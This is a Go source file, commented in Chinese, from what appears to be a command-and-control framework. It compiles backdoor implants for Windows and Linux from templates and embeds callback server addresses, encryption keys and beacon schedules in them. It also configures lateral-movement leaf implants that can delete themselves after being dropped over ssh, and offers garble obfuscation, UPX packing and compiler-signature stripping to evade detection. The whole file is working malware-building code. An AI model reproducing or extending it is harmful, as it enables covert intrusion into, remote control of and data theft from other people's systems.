// Package builder 实现端点的编译管理器：把后门源码模板编译成植入端二进制。
//
// 编译发生在端点机器上（开发设想.md 中的"编译管理器"），产物路径返回给调用方，
// 由调用方推送到文件 worker 或落库，本包不直接依赖文件 worker。
//
// 生成的后门配置包含两套地址：
//   - 控制面 SERVER/PORT + API[6]：上线、心跳取任务、结果回报、进程/目录回报、终端
//   - 数据面 RSERVER/RPORT + RAPI[7]：文件收发，默认文件 worker；
//     任务内容里若指定了别的文件 worker，后门以指令中的为准
package builder

import (
	"crypto/rand"
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync/atomic"
	"time"

	"xuantong/pkg/beaconprofile"
	"xuantong/sdk/beaconcrypto"
	"xuantong/sdk/routes"
	"xuantong/sdk/util"
)

// Options 是一次编译请求的参数（与前端表单一致）。
type Options struct {
	OS   string // linux / windows
	Arch string // amd64 / arm64 / arm / 386
	// FileTransport 是文件收发使用的传输："http" 或 "ws"。
	//
	// 文件收发在**编译期**定死：产物里只保留所选传输的一条收发路径，
	// 不并存两套实现靠运行时分支切换。空按缺省（WebSocket）。
	FileTransport string
	// CloudFunc 表示控制面经云函数地址上线（"yes" / "no"）。
	//
	// 与文件传输无关：它决定配置里是否写入云函数回连地址。
	CloudFunc string // yes / no
	UPX       string // yes / no
	CGO       string // yes / no
	Garble    string // yes / no
	// LegacyWin 选择兼容 Windows 7/2008R2/2012 的旧版工具链："yes"/"no"；
	// 空表示按 Builder.LegacyWindows 配置默认。仅对 windows 目标生效。
	LegacyWin string
	Operator  string
}

// LateralOptions 是本次编译的横向链路叶子配置；nil 表示直连载荷。
type LateralOptions struct {
	LinkID         string
	LinkKey        string
	Transport      string
	Direction      string
	Address        string
	ConnectTimeout int
	RetryInterval  int
	// BeaconSalt 可选：横向叶子使用独立的主机标识盐，避免与父级同机时
	// beacon_id 撞车（真实横向通常在不同主机，但同机/克隆场景也需要区分）。
	BeaconSalt string
	// SelfDelete 让叶子启动时删除自身二进制（ssh 投递落地 /tmp 后自清，
	// Linux 运行中可 unlink；Windows 树不写该值）。
	SelfDelete bool
}

// Artifact 是编译产物。
type Artifact struct {
	Path     string // 本地文件路径（调用方负责后续处理与清理）
	Filename string
	Size     string // 人类可读大小
	Arch     string
	// PayloadSalt 是这份产物的载荷标识（hex 32 字符）：监听器用它确认
	// 上线的客户端就是自己发出去的这份载荷。登记进产物元数据供操作员溯源。
	PayloadSalt string
}

// Builder 持有编译工具链与目标地址配置。
type Builder struct {
	BeaconsDir string // 后门源码模板根目录（按协议分目录），如 ./beacons
	Protocol   string // 本端点的指令传输协议，决定用哪棵模板树：http / websocket / tcp
	WorkDir    string // 编译临时目录，如 ./beacons/temp
	OutputDir  string // 产物落地目录，如 ./beacons/out

	Yun string // 云函数回连地址（可选）

	// 控制面地址（本端点）
	Server  string
	Port    string
	Control []string

	// 默认数据面地址（文件 worker）与路由
	ResourceServer string
	ResourcePort   string
	Data           []string

	// 控制面 profile 与握手材料（正常启动时由装配层写入）。
	//
	// profile 用原子指针持有：塑形配置可被远程热改，而编译可能正在读它——
	// 换指针是原子的，编译要么读到旧配置、要么读到新配置，不会读到中间态。
	profile      atomic.Pointer[beaconprofile.Profile]
	RSAPublicKey string
	BeaconSalt   string
	TLSEnabled   bool
	TLSPin       string

	// PayloadSecret 是监听器秘密（32 字节原始值）：编译期用它从载荷标识
	// 派生载荷密钥。它只参与派生，绝不写进产物、绝不回传、绝不进日志。
	PayloadSecret []byte

	// Lateral 非 nil 时编译横向链路叶子：控制面 HTTP 客户端走 link stream。
	Lateral *LateralOptions

	// 工具链
	GoBin      string
	GarbleBin  string
	UPXBin     string
	MangleBin  string
	MingwGCC   string // stager 交叉编译（x86_64-w64-mingw32-gcc）
	MingwStrip string // stager 去符号（x86_64-w64-mingw32-strip）

	// LegacyGoBin 是兼容 Windows 7 / Server 2008R2 / 2012 的旧版 Go（≤1.21）。
	// 为空表示未配置，生成页的「兼容旧系统」选项不可选。
	LegacyGoBin string
	// LegacyWindows 为 true 时所有 Windows 载荷默认走 LegacyGoBin；
	// 横向叶子没有逐次选项，老系统横向依赖这个默认值。
	LegacyWindows bool
}

// SetProfile 替换编译期使用的塑形配置（节点启动时按本地配置装配）。
func (b *Builder) SetProfile(p beaconprofile.Profile) {
	b.profile.Store(&p)
}

// Profile 返回编译期使用的塑形配置快照。
func (b *Builder) Profile() beaconprofile.Profile {
	if p := b.profile.Load(); p != nil {
		return *p
	}
	return beaconprofile.Profile{}
}

// WithControlPlane 按本次请求的公开地址临时改写控制面地址，返回还原函数。
//
// 公开地址可在运行期被 ModConfig 修改。若由 ModConfig 直接写 Builder 字段，
// 就会与可能持续数分钟的编译并发改写同一字段（且 ModConfig 的 8 秒超时会被编译阻塞）。
// 因此运行期只更新 worker 自己的地址快照，编译时再由这里带入模板。
// addr 为空时保持现有值。调用方须串行化编译（本方法不做并发保护）。
func (b *Builder) WithControlPlane(addr string) (restore func()) {
	oldServer, oldPort := b.Server, b.Port
	if addr != "" {
		h, p, err := net.SplitHostPort(addr)
		if err != nil {
			h, p = addr, ""
		}
		b.Server, b.Port = h, p
	}
	return func() { b.Server, b.Port = oldServer, oldPort }
}

// WithDataPlane 按目标文件 worker 切换本次编译的数据面配置，返回还原函数。
func (b *Builder) WithDataPlane(beaconAddr string, routes []string, yun string) (restore func()) {
	oldServer, oldPort, oldData, oldYun := b.ResourceServer, b.ResourcePort, b.Data, b.Yun
	if beaconAddr != "" {
		h, p, err := net.SplitHostPort(beaconAddr)
		if err != nil {
			h, p = beaconAddr, ""
		}
		b.ResourceServer, b.ResourcePort = h, p
	}
	if len(routes) > 0 {
		b.Data = routes
	}
	if yun != "" {
		b.Yun = yun
	}
	return func() {
		b.ResourceServer, b.ResourcePort, b.Data, b.Yun = oldServer, oldPort, oldData, oldYun
	}
}

// WithLateral 按本次请求设置横向叶子配置，返回还原函数。
//
// 调用方须串行化编译（本方法不做并发保护）。nil 表示编译直连载荷。
func (b *Builder) WithLateral(opt *LateralOptions) (restore func()) {
	old := b.Lateral
	b.Lateral = opt
	return func() { b.Lateral = old }
}

// Beacons 编译后门二进制，返回产物信息。
func (b *Builder) Beacons(opt Options) (*Artifact, error) {
	if opt.OS != "linux" && opt.OS != "windows" {
		return nil, fmt.Errorf("不支持的系统类型：%s", opt.OS)
	}
	srcDir, err := b.templateDir(strings.ToUpper(opt.OS[:1]) + opt.OS[1:]) // Linux / Windows
	if err != nil {
		return nil, err
	}
	if err := b.checkProfile(); err != nil {
		return nil, err
	}
	if err := b.checkDataPlane(); err != nil {
		return nil, err
	}
	if _, err := os.Stat(srcDir); err != nil {
		return nil, fmt.Errorf("后门源码模板不存在：%s", srcDir)
	}

	base := strconv.Itoa(int(time.Now().UnixNano()))
	if err := os.MkdirAll(b.WorkDir, 0755); err != nil {
		return nil, err
	}
	tempDir := filepath.Join(b.WorkDir, base)
	if err := os.MkdirAll(b.OutputDir, 0755); err != nil {
		return nil, err
	}
	// 拷贝模板到临时目录编译，编译完清理
	if err := util.CopyDir(srcDir, tempDir); err != nil {
		return nil, fmt.Errorf("创建临时文件夹错误：%w", err)
	}
	defer os.RemoveAll(tempDir)

	// 写入后门配置
	saltHex, keyHex, err := b.payloadMaterial()
	if err != nil {
		return nil, err
	}
	if err := os.WriteFile(filepath.Join(tempDir, "config", "conf.go"), []byte(b.genConfig(opt, saltHex, keyHex)), 0644); err != nil {
		return nil, fmt.Errorf("写入配置数据错误：%w", err)
	}

	filename := base
	if opt.OS == "windows" {
		filename += ".exe"
	} else {
		filename += ".elf"
	}
	// 编译命令在临时目录里执行，产物路径必须是绝对路径，
	// 否则相对路径会落到临时目录下的同名子路径里（编译"成功"但文件找不到）
	output, err := filepath.Abs(filepath.Join(b.OutputDir, filename))
	if err != nil {
		return nil, err
	}

	if err := b.compile(opt, tempDir, output); err != nil {
		return nil, err
	}

	// UPX 压缩
	if opt.UPX == "yes" {
		if out, err := b.run(b.UPXBin, "--best", output); err != nil {
			_ = os.Remove(output)
			return nil, fmt.Errorf("upx压缩错误：%v %s", err, out)
		}
	}
	// Mangle 去除编译器特征。Mangle 只处理 PE：对 ELF 跑会把只读数据改坏
	//（实测会把 strconv 的数字表覆写成随机十六进制，Itoa(3) 变成 "2"，
	// 代理隧道能力声明因此发错版本），所以仅对 Windows 产物启用。
	if opt.OS == "windows" {
		if out, err := b.run(b.MangleBin, "-I", output, "-M", "-O", output); err != nil {
			_ = os.Remove(output)
			return nil, fmt.Errorf("Mangle去除特征错误：%v %s", err, out)
		}
	}

	info, err := os.Stat(output)
	size := "未知"
	if err == nil {
		size = util.FormatFileSize(info.Size())
	}
	return &Artifact{Path: output, Filename: filename, Size: size, Arch: opt.Arch, PayloadSalt: saltHex}, nil
}

// payloadMaterial 生成本次编译的载荷标识与派生出的载荷密钥。
//
// 载荷标识每次编译都重新随机生成（不复用、不从内容派生），保证两份产物
// 的密钥不同；载荷密钥由监听器秘密从载荷标识派生（HMAC-SHA256），
// 只写进产物——监听器秘密本身绝不进产物。
func (b *Builder) payloadMaterial() (saltHex, keyHex string, err error) {
	if len(b.PayloadSecret) == 0 {
		return "", "", fmt.Errorf("监听器秘密缺失（worker 未完成正常启动初始化）")
	}
	salt := make([]byte, 16)
	if _, err := rand.Read(salt); err != nil {
		return "", "", fmt.Errorf("生成载荷标识失败：%w", err)
	}
	key := beaconcrypto.DerivePayloadKey(b.PayloadSecret, salt)
	return hex.EncodeToString(salt), hex.EncodeToString(key), nil
}

// useLegacyWindows 判断本次编译是否走兼容旧系统的工具链。
//
// 优先级：请求里的显式选择 > 节点配置默认。只对 Windows 目标生效；
// 未配置 LegacyGoBin 时永远返回 false（菜单也会把该选项置灰）。
func (b *Builder) useLegacyWindows(opt Options) bool {
	if opt.OS != "windows" || strings.TrimSpace(b.LegacyGoBin) == "" {
		return false
	}
	switch strings.ToLower(strings.TrimSpace(opt.LegacyWin)) {
	case "yes", "true", "1":
		return true
	case "no", "false", "0":
		return false
	}
	return b.LegacyWindows
}

// compile 调用 go build 或 garble build。
func (b *Builder) compile(opt Options, dir, output string) error {
	buildArgs := []string{"build", "-ldflags", "-s -w", "-trimpath", "-buildvcs=false", "-mod=vendor", "-o", output}
	bin := b.GoBin
	args := buildArgs
	legacy := b.useLegacyWindows(opt)
	// garble 由当前工具链构建，内部会调用同版本的 go；切到旧版工具链后混用
	// 会混淆失败或产出不可控的字节。旧系统构建以「能跑」为先，选了 legacy
	// 就忽略 garble（生成页的帮助文本已注明）。
	if opt.OS == "windows" && opt.Garble == "yes" && !legacy {
		bin = b.GarbleBin
		args = []string{"-literals", "-tiny", "-seed=random",
			"build", "-ldflags", "-s -w", "-trimpath", "-mod=vendor", "-o", output}
	}
	if legacy {
		bin = b.LegacyGoBin
	}
	env := []string{
		"GOOS=" + opt.OS,
		"GOARCH=" + opt.Arch,
		"CGO_ENABLED=" + opt.CGO,
	}
	if legacy {
		// 旧版 Go 不认识 GOTOOLCHAIN；显式置 local 防止环境里残留的
		// GOTOOLCHAIN 触发工具链自动下载（离线构建机会直接失败）。
		env = append(env, "GOTOOLCHAIN=local")
	}
	if out, err := b.runEnv(dir, append(env, os.Environ()...), bin, args...); err != nil {
		if opt.Garble == "yes" && opt.OS == "windows" && !legacy {
			return fmt.Errorf("garble编译错误：%v %s", err, out)
		}
		return fmt.Errorf("编译错误：%v %s", err, out)
	}
	if legacy {
		// 兜底校验：工具链配错时（比如把 1.27 填进 go_legacy）产物在旧系统上
		// 会在加载阶段被拒，这里提前报错，避免「生成成功但跑不起来」。
		if err := checkLegacyPE(output); err != nil {
			_ = os.Remove(output)
			return err
		}
	}
	return nil
}

// checkLegacyPE 校验产物 PE 子系统版本不高于 Windows 7（6.1）。
//
// Go 1.21+ 把 MajorSubsystemVersion 钉到 10.0，Win7/2008R2/2012 的加载器
// 会直接拒绝（"不是有效的 Win32 应用程序"）。这里只读文件头，不做修改。
func checkLegacyPE(path string) error {
	data, err := os.ReadFile(path)
	if err != nil {
		return fmt.Errorf("读取产物失败：%w", err)
	}
	if len(data) < 0x40 || data[0] != 'M' || data[1] != 'Z' {
		return fmt.Errorf("产物不是 PE 文件，无法校验旧系统兼容性")
	}
	e := int(binary.LittleEndian.Uint32(data[0x3C:]))
	if e <= 0 || e+24+72 > len(data) || string(data[e:e+4]) != "PE\x00\x00" {
		return fmt.Errorf("产物 PE 头不完整，无法校验旧系统兼容性")
	}
	optOff := e + 24
	magic := binary.LittleEndian.Uint16(data[optOff:])
	var subOff int
	switch magic {
	case 0x20B: // PE32+
		subOff = optOff + 48
	case 0x10B: // PE32
		subOff = optOff + 44
	default:
		return fmt.Errorf("产物 PE 可选头类型未知（0x%x）", magic)
	}
	if subOff+4 > len(data) {
		return fmt.Errorf("产物 PE 可选头被截断")
	}
	major := binary.LittleEndian.Uint16(data[subOff:])
	minor := binary.LittleEndian.Uint16(data[subOff+2:])
	if major > 6 || (major == 6 && minor > 1) {
		return fmt.Errorf("旧系统兼容构建失败：产物子系统版本为 %d.%d，Windows 7/2012 无法加载"+
			"（请检查 go_legacy 是否指向 Go ≤1.21 的工具链）", major, minor)
	}
	return nil
}

// ProtocolDir 返回本端点所用协议模板树的路径（beacons/<协议>）。
func (b *Builder) ProtocolDir() string {
	protocol := b.Protocol
	if protocol == "" {
		protocol = "http"
	}
	return filepath.Join(b.BeaconsDir, protocol)
}

// templateDir 解析协议模板树下的子路径，并在模板缺失时给出可执行的提示。
func (b *Builder) templateDir(elem ...string) (string, error) {
	if !hasTemplateTree(b.ProtocolDir()) {
		return "", fmt.Errorf("协议 %q 的后门模板树尚未提供：%s（当前可选：%s）",
			b.ProtocolOrDefault(), b.ProtocolDir(), b.availableProtocols())
	}
	return filepath.Join(append([]string{b.ProtocolDir()}, elem...)...), nil
}

// ProtocolOrDefault 返回生效的协议名。
func (b *Builder) ProtocolOrDefault() string {
	if b.Protocol == "" {
		return "http"
	}
	return b.Protocol
}

// availableProtocols 列出模板根目录下已提供模板树的协议名。
func (b *Builder) availableProtocols() string {
	entries, err := os.ReadDir(b.BeaconsDir)
	if err != nil {
		return "无"
	}
	names := make([]string, 0, len(entries))
	for _, e := range entries {
		if e.IsDir() && hasTemplateTree(filepath.Join(b.BeaconsDir, e.Name())) {
			names = append(names, e.Name())
		}
	}
	if len(names) == 0 {
		return "无"
	}
	return strings.Join(names, ", ")
}

// hasTemplateTree 判断一个协议目录里是否真的放了模板树。
//
// 只看是否存在子目录：按协议分目录后，只有 README 的预留目录（websocket/tcp）
// 与运行期生成的 temp/out 都不算模板树，避免把它们当成"可用协议"。
func hasTemplateTree(dir string) bool {
	entries, err := os.ReadDir(dir)
	if err != nil {
		return false
	}
	for _, e := range entries {
		if e.IsDir() {
			return true
		}
	}
	return false
}

// checkProfile 校验控制面 profile 与握手材料完整。
func (b *Builder) checkProfile() error {
	p := b.Profile()
	p.ApplyDefaults()
	p.Normalize()
	if err := p.Validate(); err != nil {
		return fmt.Errorf("控制面 profile 非法：%w", err)
	}
	if b.RSAPublicKey == "" {
		return fmt.Errorf("RSA 公钥缺失（worker 未完成正常启动初始化）")
	}
	if b.BeaconSalt == "" {
		return fmt.Errorf("beacon salt 缺失（worker 未完成正常启动初始化）")
	}
	if (p.TLS.Enabled || b.TLSEnabled) && b.TLSPin == "" && p.TLS.PinSHA256 == "" {
		return fmt.Errorf("TLS 已启用但证书 SPKI pin 缺失")
	}
	return nil
}

// checkDataPlane 校验数据面配置完整。
//
// 后门编译期写死 RAPI 数组，条数为 0 会让后门在上线后的第一次文件操作时
// 下标越界崩掉——宁可现在报错，也不要产出会静默死掉的植入物。
func (b *Builder) checkDataPlane() error {
	if len(b.Control) == 0 {
		return fmt.Errorf("控制面路由为空，无法生成后门")
	}
	if b.ResourceServer == "" || b.ResourcePort == "" {
		return fmt.Errorf("文件 worker 的数据面地址/路由缺失（master 未在 Generate 请求中携带目标文件 worker 信息）")
	}
	if len(b.Data) <= routes.IdxStage {
		return fmt.Errorf("数据面路由不足 %d 条（当前 %d 条），无法写入 stage 分段路由", routes.DataCount, len(b.Data))
	}
	return nil
}

// genConfig 生成后门侧的 config/conf.go。
// 注意：字符串数组最后一项不能带逗号（沿用旧模板的写法）。
func (b *Builder) genConfig(opt Options, payloadSalt, payloadKey string) string {
	beaconSalt := b.BeaconSalt
	if b.Lateral != nil && b.Lateral.BeaconSalt != "" {
		beaconSalt = b.Lateral.BeaconSalt
	}
	return b.genConfigHTTP(opt.CloudFunc, opt.FileTransport, profileImportPath(opt.OS), beaconSalt, payloadSalt, payloadKey)
}

// profileImportPath 返回模板树的 profile 包导入路径。
func profileImportPath(osName string) string {
	if strings.EqualFold(osName, "windows") {
		return "trojan_for_windows/profile"
	}
	return "trojan_for_linux/profile"
}

// genConfigHTTP 渲染配置（后门与 shellcode 模板共用）。
//
// cloudFunc 为 "yes" 时写入云函数回连地址（控制面经云函数上线）；
// transport 是文件收发的传输方式（"http" / "ws"，空按缺省 WebSocket）。
//
// beaconSalt 是写进产物的监听器级主机标识盐；shellcode 构建传构建级独立盐，
// 普通后门构建传监听器级盐。payloadSalt/payloadKey 是本次构建的载荷身份材料。
func (b *Builder) genConfigHTTP(cloudFunc, transport, profileImport, beaconSalt, payloadSalt, payloadKey string) string {
	if profileImport == "" {
		profileImport = profileImportPath("windows")
	}
	yun := ""
	if cloudFunc == "yes" {
		yun = b.Yun
	}
	if transport == "" {
		transport = defaultFileTransport
	}
	p := b.Profile()
	p.ApplyDefaults()
	p.Normalize()
	if b.Lateral != nil {
		// 横向载荷的控制面不直连，代理会绕过链路 dialer，必须关闭。
		p.Transport.Proxy.Mode = "none"
		p.Transport.Proxy.URL = ""
	}
	if b.TLSEnabled {
		p.TLS.Enabled = true
	}
	if b.TLSPin != "" {
		p.TLS.PinSHA256 = b.TLSPin
	}

	killUnix := int64(0)
	if p.Scheduler.KillDate != "" {
		if t, err := beaconprofile.ParseKillDate(p.Scheduler.KillDate); err == nil {
			killUnix = t.Unix()
		}
	}
	workStart, workEnd, workMask := 0, 0, 0
	if p.Scheduler.WorkingHours.Enabled {
		if h, m, err := beaconprofile.ParseHourMinute(p.Scheduler.WorkingHours.Start); err == nil {
			workStart = h*60 + m
		}
		if h, m, err := beaconprofile.ParseHourMinute(p.Scheduler.WorkingHours.End); err == nil {
			workEnd = h*60 + m
		}
		days := p.Scheduler.WorkingHours.Days
		if len(days) == 0 {
			days = []int{0, 1, 2, 3, 4, 5, 6}
		}
		for _, d := range days {
			if d >= 0 && d <= 6 {
				workMask |= 1 << uint(d)
			}
		}
	}

	var sb strings.Builder
	sb.WriteString("package config\n\n")
	sb.WriteString("import \"" + profileImport + "\"\n\n")
	sb.WriteString("// FILE_TRANSPORT 是文件收发的传输方式：编译期定死，产物里只有这一条路径。\n")
	sb.WriteString("const FILE_TRANSPORT=" + strconv.Quote(transport) + "\n")
	sb.WriteString("var YUN=" + strconv.Quote(yun) + "\n")
	sb.WriteString("var SERVER=" + strconv.Quote(b.Server) + "\n")
	sb.WriteString("var PORT=" + strconv.Quote(b.Port) + "\n")
	sb.WriteString("var API=" + goStringArray(b.Control))
	sb.WriteString("\n\n")
	sb.WriteString("var RSERVER=" + strconv.Quote(b.ResourceServer) + "\n")
	sb.WriteString("var RPORT=" + strconv.Quote(b.ResourcePort) + "\n")
	sb.WriteString("var RAPI=" + goStringArray(b.Data))
	sb.WriteString("\n\n")
	sb.WriteString("// RSA_PUBLIC_KEY 与 BEACON_SALT 由 http_bind_worker 在编译期写入。\n")
	sb.WriteString("var RSA_PUBLIC_KEY=" + strconv.Quote(b.RSAPublicKey) + "\n")
	sb.WriteString("var BEACON_SALT=" + strconv.Quote(beaconSalt) + "\n\n")
	sb.WriteString("// PAYLOAD_SALT 与 PAYLOAD_KEY 由 http_bind_worker 在编译期写入：\n")
	sb.WriteString("// 载荷标识与由监听器秘密派生的载荷密钥，用于握手的载荷身份证明。\n")
	sb.WriteString("var PAYLOAD_SALT=" + strconv.Quote(payloadSalt) + "\n")
	sb.WriteString("var PAYLOAD_KEY=" + strconv.Quote(payloadKey) + "\n\n")
	if b.Lateral != nil {
		sb.WriteString("func init() {\nLATERAL = LateralConfig{\n")
		sb.WriteString("Enabled: true,\n")
		sb.WriteString("LinkID: " + strconv.Quote(b.Lateral.LinkID) + ",\n")
		sb.WriteString("LinkKey: " + strconv.Quote(b.Lateral.LinkKey) + ",\n")
		sb.WriteString("Transport: " + strconv.Quote(b.Lateral.Transport) + ",\n")
		sb.WriteString("Direction: " + strconv.Quote(b.Lateral.Direction) + ",\n")
		sb.WriteString("Address: " + strconv.Quote(b.Lateral.Address) + ",\n")
		sb.WriteString("ConnectTimeout: " + strconv.Itoa(b.Lateral.ConnectTimeout) + ",\n")
		sb.WriteString("RetryInterval: " + strconv.Itoa(b.Lateral.RetryInterval) + ",\n")
		if b.Lateral.SelfDelete {
			sb.WriteString("SelfDelete: true,\n")
		}
		sb.WriteString("}\n}\n\n")
	}
	sb.WriteString("var PROFILE = profile.Profile{\n")
	sb.WriteString("Name: " + strconv.Quote(p.Name) + ",\n")
	sb.WriteString("MountPrefix: " + strconv.Quote(p.MountPrefix) + ",\n")
	sb.WriteString("Method: " + strconv.Quote(p.Transport.Method) + ",\n")
	sb.WriteString("UserAgent: " + strconv.Quote(p.Transport.UserAgent) + ",\n")
	sb.WriteString("ContentType: " + strconv.Quote(p.Transport.ContentType) + ",\n")
	sb.WriteString("Headers: " + renderStringMap(p.Transport.Headers) + ",\n")
	sb.WriteString("TimeoutSeconds: " + strconv.Itoa(p.Transport.TimeoutSeconds) + ",\n")
	sb.WriteString("HostHeader: " + strconv.Quote(p.Transport.HostHeader) + ",\n")
	sb.WriteString("ProxyMode: " + strconv.Quote(p.Transport.Proxy.Mode) + ",\n")
	sb.WriteString("ProxyURL: " + strconv.Quote(p.Transport.Proxy.URL) + ",\n")
	sb.WriteString("RequestUserField: " + strconv.Quote(p.Envelope.RequestUserField) + ",\n")
	sb.WriteString("RequestDataField: " + strconv.Quote(p.Envelope.RequestDataField) + ",\n")
	sb.WriteString("ResponseUserField: " + strconv.Quote(p.Envelope.ResponseUserField) + ",\n")
	sb.WriteString("ResponseDataField: " + strconv.Quote(p.Envelope.ResponseDataField) + ",\n")
	sb.WriteString("MsgField: " + strconv.Quote(p.Envelope.MsgField) + ",\n")
	sb.WriteString("StatusField: " + strconv.Quote(p.Envelope.StatusField) + ",\n")
	sb.WriteString("Encoding: " + strconv.Quote(p.Encoding) + ",\n")
	sb.WriteString("PaddingMaxBytes: " + strconv.Itoa(p.Padding.MaxBytes) + ",\n")
	sb.WriteString("ResponseHeaders: " + renderStringMap(p.Response.Headers) + ",\n")
	sb.WriteString("StatusOK: " + strconv.Itoa(p.Response.StatusOK) + ",\n")
	sb.WriteString("StatusError: " + strconv.Itoa(p.Response.StatusError) + ",\n")
	sb.WriteString("StatusInvalidSession: " + strconv.Itoa(p.Response.StatusInvalidSession) + ",\n")
	sb.WriteString("TLSEnabled: " + strconv.FormatBool(p.TLS.Enabled) + ",\n")
	sb.WriteString("TLSServerName: " + strconv.Quote(p.TLS.ServerName) + ",\n")
	sb.WriteString("TLSPinSHA256: " + strconv.Quote(p.TLS.PinSHA256) + ",\n")
	sb.WriteString("CryptoIDHeader: " + strconv.Quote(p.Crypto.IDHeader) + ",\n")
	sb.WriteString("CryptoHandshakeHeader: " + strconv.Quote(p.Crypto.HandshakeHeader) + ",\n")
	sb.WriteString("TimestampSkewSeconds: " + strconv.Itoa(p.Crypto.TimestampSkewSeconds) + ",\n")
	sb.WriteString("SleepSeconds: " + strconv.Itoa(p.Scheduler.SleepSeconds) + ",\n")
	sb.WriteString("JitterPercent: " + strconv.Itoa(p.Scheduler.JitterPercent) + ",\n")
	sb.WriteString("MaxRetry: " + strconv.Itoa(p.Scheduler.MaxRetry) + ",\n")
	sb.WriteString("RetryBackoffSeconds: " + strconv.Itoa(p.Scheduler.RetryBackoffSeconds) + ",\n")
	sb.WriteString("RetryBackoffMaxSeconds: " + strconv.Itoa(p.Scheduler.RetryBackoffMaxSeconds) + ",\n")
	sb.WriteString("KillUnix: " + strconv.FormatInt(killUnix, 10) + ",\n")
	sb.WriteString("WorkStartMin: " + strconv.Itoa(workStart) + ",\n")
	sb.WriteString("WorkEndMin: " + strconv.Itoa(workEnd) + ",\n")
	sb.WriteString("WorkDaysMask: " + strconv.Itoa(workMask) + ",\n")
	sb.WriteString("OutOfHoursSleepSeconds: " + strconv.Itoa(p.Scheduler.WorkingHours.OutOfHoursSleepSeconds) + ",\n")
	sb.WriteString("RequestExtraFields: " + renderStringMap(p.Transport.ExtraFields) + ",\n")
	sb.WriteString("AliveSuffixes: " + goStringSlice(p.Shapes.Alive.Suffixes) + ",\n")
	sb.WriteString("HeartbeatSuffixes: " + goStringSlice(p.Shapes.Heartbeat.Suffixes) + ",\n")
	sb.WriteString("ResultSuffixes: " + goStringSlice(p.Shapes.Result.Suffixes) + ",\n")
	sb.WriteString("ProcessSuffixes: " + goStringSlice(p.Shapes.Process.Suffixes) + ",\n")
	sb.WriteString("FileDirSuffixes: " + goStringSlice(p.Shapes.FileDir.Suffixes) + ",\n")
	sb.WriteString("HeartbeatMethodGET: " + strconv.FormatBool(p.Shapes.Heartbeat.MethodGET) + ",\n")
	sb.WriteString("HeartbeatQueryField: " + strconv.Quote(p.Shapes.Heartbeat.QueryField) + ",\n")
	sb.WriteString("}\n")
	return sb.String()
}

// goStringSlice 渲染成 Go 字符串切片字面量。
func goStringSlice(items []string) string {
	if len(items) == 0 {
		return "[]string{}"
	}
	quoted := make([]string, 0, len(items))
	for _, it := range items {
		quoted = append(quoted, strconv.Quote(it))
	}
	return "[]string{" + strings.Join(quoted, ", ") + "}"
}

// goStringArray 渲染成 Go 字符串数组字面量，不带结尾逗号。
func goStringArray(items []string) string {
	quoted := make([]string, 0, len(items))
	for _, it := range items {
		quoted = append(quoted, strconv.Quote(it))
	}
	return "[" + strconv.Itoa(len(items)) + "]string{" + strings.Join(quoted, ",") + "}"
}

// renderStringMap 渲染稳定顺序的 map[string]string 字面量。
func renderStringMap(m map[string]string) string {
	if len(m) == 0 {
		return "map[string]string{}"
	}
	keys := make([]string, 0, len(m))
	for k := range m {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	parts := make([]string, 0, len(keys))
	for _, k := range keys {
		parts = append(parts, strconv.Quote(k)+": "+strconv.Quote(m[k]))
	}
	return "map[string]string{" + strings.Join(parts, ", ") + "}"
}

// run 在工作目录执行命令。
func (b *Builder) run(name string, args ...string) (string, error) {
	return b.runEnv("", nil, name, args...)
}

func (b *Builder) runEnv(dir string, env []string, name string, args ...string) (string, error) {
	cmd := exec.Command(name, args...)
	if dir != "" {
		cmd.Dir = dir
	}
	if env != nil {
		cmd.Env = env
	}
	out, err := cmd.CombinedOutput()
	return string(out), err
}

// CleanupStale 清理上次运行残留的编译临时目录与产物。
//
// 编译流程用 defer 删除临时目录，产物也在推送后删除——但进程被 kill
// （OOM、运维重启、宿主断电）时 defer 不会执行，beacons/temp/<纳秒>/ 下的
// 整棵源码树与 beacons/out/ 下的植入体就留在磁盘上。
//
// 残留物是取证与滥用的现成素材：临时目录里有生成的 config/conf.go，
// 内含 RSA 公钥、beacon_salt、payload_salt 与 payload_key——payload_key
// 是监听器秘密的派生值，拿到它就能为任意主机标识伪造载荷证明。
// 产物本身则是可直接投放的植入体。
//
// 节点启动时调用一次：此刻还没有任何进行中的编译，目录里的东西一定是残留。
func (b *Builder) CleanupStale() error {
	if err := b.cleanupDir(b.WorkDir, "编译临时目录"); err != nil {
		return err
	}
	return b.cleanupDir(b.OutputDir, "产物目录")
}

// cleanupDir 清空指定目录下的内容，但保留目录本身。
func (b *Builder) cleanupDir(dir, label string) error {
	if dir == "" {
		return nil
	}
	entries, err := os.ReadDir(dir)
	if err != nil {
		if os.IsNotExist(err) {
			return nil
		}
		return err
	}
	for _, entry := range entries {
		target := filepath.Join(dir, entry.Name())
		if err := os.RemoveAll(target); err != nil {
			return fmt.Errorf("清理%s残留 %s 失败：%w", label, target, err)
		}
	}
	return nil
}

// defaultFileTransport 是文件收发的缺省传输方式（WebSocket）。
//
// 与生成菜单里「文件传输」互斥组的默认项一致：操作员不选时按它编译。
const defaultFileTransport = "ws"
